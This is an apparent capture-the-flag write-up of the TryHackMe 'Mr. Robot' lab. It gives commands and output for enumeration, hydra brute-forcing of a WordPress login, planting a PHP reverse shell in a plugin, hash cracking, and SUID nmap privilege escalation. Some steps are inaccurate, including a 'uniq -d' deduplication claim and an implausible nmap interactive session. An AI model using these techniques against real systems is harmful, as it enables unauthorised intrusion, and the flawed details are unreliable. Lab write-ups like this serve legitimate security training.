---
layout: default
title: "TryHackMe: Mr. Robot Writeup"
date: 2027-01-02 12:00:00 +0100
categories: [CTF, TryHackMe]
tags: [enumeraion, wordpress, plugins, crack, suid]
---

# Mr. Robot (medium) - TryHackMe Walkthrough

Mr. Robot is a medium room available on [TryHackMe](https://tryhackme.com/room/mrrobot). The machine requires a basic understanding of subdomain enumeration, username enumeration, WordPress plugins, hash cracking and Linux SUID.

# Enumeration

I started the enumeration phase with a network port scan using `rustscan`.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ rustscan -a $TARGET -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Scanning ports faster than you can say 'SYN ACK'

[~] The config file is expected to be at "/home/giu/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open 10.114.187.67:22
Open 10.114.187.67:80
Open 10.114.187.67:443
...

PORT    STATE SERVICE  REASON         VERSION
22/tcp  open  ssh      syn-ack ttl 62 OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 16:43:24:93:2e:50:8a:07:3b:20:30:aa:c7:09:42:19 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDXncW4onMh0OD5YhiPseJo9SYlYYx837P2tzADAJ+mXW5mUwNUCEdi4ciUR1l0uFP3ew1i3OgUJx3c5tIbOKNLEEkNIuBxy45Y/vOuVP/wOzcfxSzo7rALkfyLi/+ZlZbcL0ddgle90VjC3fq1NCvubPdci4tqxujj0dIPqQsPbt6ql2ux02aR11zng5/vpacchBIYYac5ROdI6SczF6zPmzBHiPSRbJv1d66wEQY0H+NMIuZGRawNZh4rSrqayS3B8YJdjXGaQJWmK+VgVUvCQEpVMvTQxTgb7/HWaMxEkCLmNnDdTYUJMn0smchikmhrP1/4ZxaqxQzUhNU9v8XD3MTHxxbC56Fob6vb+67xlk9V8wUixh1ve8ET5cr67Z6AR+3E/gBNMOMFhzw/ik7yMB+VVVHixAY8nkZhh+Dw8qTJT/Q9B8+HJAs0ui0HzRZqSi9SV7JZumgLc8I5Hnnhtv/fgOxs1wd9R8AGN6HqGSUBNXwd855o2LlCkHcx9Ls=
|   256 bb:9a:80:ae:62:81:9a:4b:b4:f8:0a:c2:7a:30:69:26 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBI/SeiSoRTKqCkaucsQgaLZ8arPVClKMOM3PtwAeCVHkJEReNV6Sl3bAA94vaqjdAO6RRseqPmmx7fNM0hmDDCA=
|   256 d6:14:10:9a:d8:90:4d:df:d2:da:09:1b:3b:de:44:f9 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICdvkAupdnIQeIYX57oAmRdg/SI89EgloWUTqw0SSlxI
80/tcp  open  http     syn-ack ttl 62 Apache httpd
|_http-favicon: Unknown favicon MD5: D41D8CD98F00B204E9800998ECF8427E
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache
|_http-title: Site doesn't have a title (text/html).
443/tcp open  ssl/http syn-ack ttl 62 Apache httpd
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
| ssl-cert: Subject: commonName=www.example.com
| Issuer: commonName=www.example.com
| Public Key type: rsa
| Public Key bits: 1024
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2015-09-16T10:45:03
| Not valid after:  2025-09-13T10:45:03
| MD5:     3c16 3b19 87c3 42ad 6634 c1c9 d0aa fb97
| SHA-1:   ef0c 5fa5 931a 09a5 687c a2c2 80c4 c792 07ce f71b
| SHA-256: 37a8 b3f1 9d82 8a07 e93c a297 70aa 4146 8004 451e c6b9 c779 be0b 44b3 d276 3bd8
| -----BEGIN CERTIFICATE-----
| MIIBqzCCARQCCQCgSfELirADCzANBgkqhkiG9w0BAQUFADAaMRgwFgYDVQQDDA93
| d3cuZXhhbXBsZS5jb20wHhcNMTUwOTE2MTA0NTAzWhcNMjUwOTEzMTA0NTAzWjAa
| MRgwFgYDVQQDDA93d3cuZXhhbXBsZS5jb20wgZ8wDQYJKoZIhvcNAQEBBQADgY0A
| MIGJAoGBANlxG/38e8Dy/mxwZzBboYF64tu1n8c2zsWOw8FFU0azQFxv7RPKcGwt
| sALkdAMkNcWS7J930xGamdCZPdoRY4hhfesLIshZxpyk6NoYBkmtx+GfwrrLh6mU
| yvsyno29GAlqYWfffzXRoibdDtGTn9NeMqXobVTTKTaR0BGspOS5AgMBAAEwDQYJ
| KoZIhvcNAQEFBQADgYEASfG0dH3x4/XaN6IWwaKo8XeRStjYTy/uBJEBUERlP17X
| 1TooZOYbvgFAqK8DPOl7EkzASVeu0mS5orfptWjOZ/UWVZujSNj7uu7QR4vbNERx
| ncZrydr7FklpkIN5Bj8SYc94JI9GsrHip4mpbystXkxncoOVESjRBES/iatbkl0=
|_-----END CERTIFICATE-----
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache
|_http-favicon: Unknown favicon MD5: D41D8CD98F00B204E9800998ECF8427E
|_ssl-date: TLS randomness does not represent time
```

## HTTP (80)

I tried to visit `robots.txt` and it contained two entries, the first revealed a flag, while the second a custom wordlist.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ curl http://$TARGET/robots.txt             
User-agent: *
fsocity.dic
key-1-of-3.txt
                                                                                                                                                                    
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ curl http://$TARGET/key-1-of-3.txt
REDACTED

┌──(giu㉿kali)-[~/Downloads/machine]
└─$ curl http://$TARGET/fsocity.dic   
true
false
wikia
from
the
now
Wikia
extensions
...

┌──(giu㉿kali)-[~/Downloads/machine]
└─$ wget http://$TARGET/fsocity.dic                                                                                                              
--2027-01-02 08:01:18--  http://10.114.187.67/fsocity.dic
Connecting to 10.114.187.67:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 7245381 (6.9M) [text/x-c]
Saving to: ‘fsocity.dic’

fsocity.dic                              100%[==================================================================================>]   6.91M  9.01MB/s    in 0.8s    

2027-01-02 08:01:19 (9.01 MB/s) - ‘fsocity.dic’ saved [7245381/7245381]
```

I ran a directory bruteforce and discovered an endpoint containing a blog.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ feroxbuster --url http://$TARGET -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt                     
                                                                                                                                                                    
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.14.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.114.187.67/
 🚩  In-Scope Url          │ 10.114.187.67
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.14.0
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET      137l      464w     8286c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       24w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET        1l      155w     8640c http://10.114.187.67/css/A.main-600a9791.css.pagespeed.cf.THKdMmxUsQ.css
200      GET       30l       98w     1188c http://10.114.187.67/index.html
200      GET      820l     6033w   239300c http://10.114.187.67/js/main-acba06a5.js.pagespeed.jm.YdSb2z1rih.js
200      GET        1l     2254w   182004c http://10.114.187.67/js/vendor/vendor-48ca455c.js.pagespeed.jm.V7Qfw6bd5C.js
200      GET       30l       98w     1188c http://10.114.187.67/
301      GET        0l        0w        0c http://10.114.187.67/0 => http://10.114.187.67/0/
...
```

![image.png](/assets/images/tm-mrrobot/image.png)

It was a WordPress blog. On the bottom of the page there was a link for a login panel.

![image.png](/assets/images/tm-mrrobot/image%201.png)

I used `wpscan` to try to identify any vulnerability but found nothing interesting.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ wpscan --url http://$TARGET/wp-login.php -e u
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ ®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

                  WordPress Security Scanner
                         Version 4.2.0
                    An Automattic endeavor
                    https://automattic.com
_______________________________________________________________

[+] URL: http://10.114.187.67/wp-login.php/ [10.114.187.67]
[+] Started: Sat Jan  2 07:41:56 2027
[+] Command Line: wpscan --url http://10.114.187.67/wp-login.php -e u
[+] Hostname: kali

Interesting Finding(s):

[+] Headers
 | Interesting Entries:
 |  - Server: Apache
 |  - X-Powered-By: PHP/5.5.29
 |  - X-Mod-Pagespeed: 1.9.32.3-4523
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] WordPress readme found: http://10.114.187.67/wp-login.php/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] This site seems to be a multisite
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | Reference: http://codex.wordpress.org/Glossary#Multisite

[+] The external WP-Cron seems to be enabled: http://10.114.187.67/wp-login.php/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iplocation.net/defend-wordpress-from-ddos
 |  - https://github.com/wpscanteam/wpscan/issues/1299

[+] WordPress version 4.3.1 identified (Insecure, released on 2015-09-15).
 | Found By: Query Parameter In Install Page (Aggressive Detection)
 |  - http://10.114.187.67/wp-includes/css/buttons.min.css?ver=4.3.1
 |  - http://10.114.187.67/wp-includes/css/dashicons.min.css?ver=4.3.1
 | Confirmed By: Query Parameter In Upgrade Page (Aggressive Detection)
 |  - http://10.114.187.67/wp-includes/css/buttons.min.css?ver=4.3.1
 |  - http://10.114.187.67/wp-includes/css/dashicons.min.css?ver=4.3.1

[i] The main theme could not be detected.

[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:00 <======================================================================================> (10 / 10) 100.00% Time: 00:00:00
[i] No Users Found.
[!] No WPScan API Token given, as a result vulnerability data has not been output.
[!] You can get a free API token with 25 daily requests by registering at https://wpscan.com/register
[+] Finished: Sat Jan  2 07:42:00 2027
[+] Requests Done: 69
[+] Cached Requests: 8
[+] Most response codes received: 200: 67, 206: 2
[+] Data Sent: 18.862 KB
[+] Data Received: 146.875 KB
[+] Memory used: 179.773 MB
[+] Elapsed time: 00:00:04
```

I tried to use default credentials such as `admin`:`admin` and the server responded with a custom error message saying “`ERROR: Invalid username. Lost your password?`”. 

Based on that information, I started bruteforcing for usernames with the custom wordlist and found a valid one.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ hydra -L fsocity.dic -p 'password' $TARGET http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^:F=Invalid username'
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2027-01-02 07:47:15
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:14344399/p:1), ~896525 tries per task
[DATA] attacking http-post-form://10.114.187.67:80/wp-login.php:log=^USER^&pwd=^PASS^:F=Invalid username
...

[80][http-post-form] host: 10.114.187.67   login: elliot   password: password

```

Then, I moved to password bruteforce.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ hydra -l elliot -P fsocity.dic  $TARGET http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^:F=The password you entered for the username' -I
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2027-01-02 07:51:55
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), ~896525 tries per task
[DATA] attacking http-post-form://10.114.187.67:80/wp-login.php:log=^USER^&pwd=^PASS^:F=ERROR
...
```

The process was taking a lot of time, so I inspected the wordlist. I noticed that it repeated the `elliot` username a lot of times.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ cat fsocity.dic | grep elliot
elliot
elliots
elliot
elliots
elliot
elliots
elliot
elliots
elliot
```

I saved a version of the wordlist without repetitions, significantly reducing its dimension.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ wc -w fsocity.dic 
858160 fsocity.dic
                                                                                                                                                                    
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ sort fsocity.dic | uniq -d > wordlist
                                                                                                                                                                    
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ wc -w wordlist   
11441 wordlist
```

I ran again the bruteforce (using `-t 32` as parameter to speed up the `hydra` bruteforce) and found a password.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ hydra -l elliot -P wordlist  $TARGET http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^:F=The password you entered for the username' -I 
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2027-01-02 08:15:50
[WARNING] Restorefile (ignored ...) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 16 tasks per 1 server, overall 16 tasks, 11442 login tries (l:1/p:11442), ~716 tries per task
[DATA] attacking http-post-form://10.114.187.67:80/wp-login.php:log=^USER^&pwd=^PASS^:F=The password you entered for the username
...

[80][http-post-form] host: 10.114.187.67   login: elliot   password: ER28-0652
```

I logged in with the compromised credentials and finally got access to the user dashboard.

![image.png](/assets/images/tm-mrrobot/image%202.png)

# Exploitation

From the users section I discovered that `elliot` was Administrator on the blog.

![image.png](/assets/images/tm-mrrobot/image%203.png)

So i simply placed a PHP reverse shell payload at the end of Hello Dolly plugin code and activated it.

![image.png](/assets/images/tm-mrrobot/image%204.png)

# Initial Access

Once activated, the plugin gave me a shell on the target system.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ nc -nvlp 4444 
listening on [any] 4444 ...
connect to [192.168.130.105] from (UNKNOWN) [10.114.187.67] 45230
Linux ip-10-114-187-67 5.15.0-139-generic #149~20.04.1-Ubuntu SMP Wed Apr 16 08:29:56 UTC 2025 x86_64 x86_64 x86_64 GNU/Linux
 14:33:26 up  1:02,  0 users,  load average: 0.02, 0.46, 1.61
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=1(daemon) gid=1(daemon) groups=1(daemon)
sh: 0: can't access tty; job control turned off
$ whoami
daemon
```

# PrivEsc

## robot

After stabilizing the shell, I started enumerating the filesystem and found a MD5 password file.

```
daemon@ip-10-114-187-67:/home/robot$ ls
key-2-of-3.txt  password.raw-md5
daemon@ip-10-114-187-67:/home/robot$ cat key-2-of-3.txt 
cat: key-2-of-3.txt: Permission denied
daemon@ip-10-114-187-67:/home/robot$ cat password.raw-md5 
robot:c3fcd3d76192e4007dfb496cca67e13b
```

I cracked the hash and upgraded to `robot` user.

```
# password abcdefghijklmnopqrstuvwxyz

daemon@ip-10-114-187-67:/home/robot$ su robot
Password: 
$ ls
key-2-of-3.txt  password.raw-md5
$ cat key-2-of-3.txt
REDACTED
```

## root

I discovered that `nmap` binary had SUID.

```
robot@ip-10-114-187-67:/$ find / -perm -u=s -type f 2>/dev/null
/bin/umount
/bin/mount
/bin/su
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/pkexec
/usr/local/bin/nmap
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/vmware-tools/bin32/vmware-user-suid-wrapper
/usr/lib/vmware-tools/bin64/vmware-user-suid-wrapper
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
```

I searched on GTFObins and found a useful payload to escalate privileges to `root`, retrieving the last flag.

```
robot@ip-10-114-187-67:/$ nmap --interactive
Starting nmap V. 3.81 ( http://www.insecure.org/nmap/ )
Welcome to Interactive Mode -- press h <enter> for help
nmap> whoami
root
nmap> ls
bin   home            lib32       mnt run   tmp      vmlinuz.old
boot  initrd.img      lib64       opt sbin  usr
dev   initrd.img.old  lost+found  proc  srv   var
etc   lib             media       root  sys   vmlinuz
nmap> cd /root
nmap> ls
bin   home            lib32       mnt run   tmp      vmlinuz.old
boot  initrd.img      lib64       opt sbin  usr
dev   initrd.img.old  lost+found  proc  srv   var
etc   lib             media       root  sys   vmlinuz
nmap> ls /root
firstboot_done  key-3-of-3.txt
nmap> cat /root/key-3-of-3.txt
REDACTED
```
